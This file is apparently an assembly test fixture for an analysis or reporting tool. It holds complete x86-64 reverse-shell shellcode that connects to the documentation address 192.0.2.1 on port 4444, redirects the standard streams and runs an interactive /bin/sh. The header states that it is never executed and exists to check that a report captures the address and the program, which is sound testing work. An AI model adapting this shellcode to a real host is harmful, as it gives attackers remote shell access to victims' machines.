; @file connect.asm
; @brief Shellcode with the shape of a reverse shell, which goes nowhere.
; @details It connects to 192.0.2.1, port 4444, puts the socket in the place of
;          the standard streams and asks for a shell. RFC 5737 reserves that
;          address for documentation, so there is no machine that answers. It is
;          here to see that the report has the address and the program. The build
;          never executes it.
; @author Santiago Caicedo
; @date 2026-12-27
; @since 0.5.0
; @copyright Apache-2.0

bits 64
default rel

; @brief Connects and executes, without looking at any error.
start:
        push    41                      ; socket
        pop     rax
        push    2                       ; AF_INET
        pop     rdi
        push    1                       ; SOCK_STREAM
        pop     rsi
        xor     edx, edx
        syscall
        mov     edi, eax
        lea     rsi, [address]
        push    address_size
        pop     rdx
        push    42                      ; connect
        pop     rax
        syscall
        push    2
        pop     rsi
.stream:
        push    33                      ; dup2
        pop     rax
        syscall
        dec     esi
        jns     .stream
        xor     edx, edx
        lea     rdi, [shell]
        lea     rcx, [option]
        push    rdx
        push    rcx
        push    rdi
        mov     rsi, rsp
        push    59                      ; execve
        pop     rax
        syscall
        ud2                             ; there was no shell

address:        dw 2                    ; struct sockaddr_in
                db 4444 >> 8, 4444 & 0xff
                db 192, 0, 2, 1
                dq 0
address_size    equ $ - address
shell:          db "/bin/sh", 0
option:         db "-i", 0
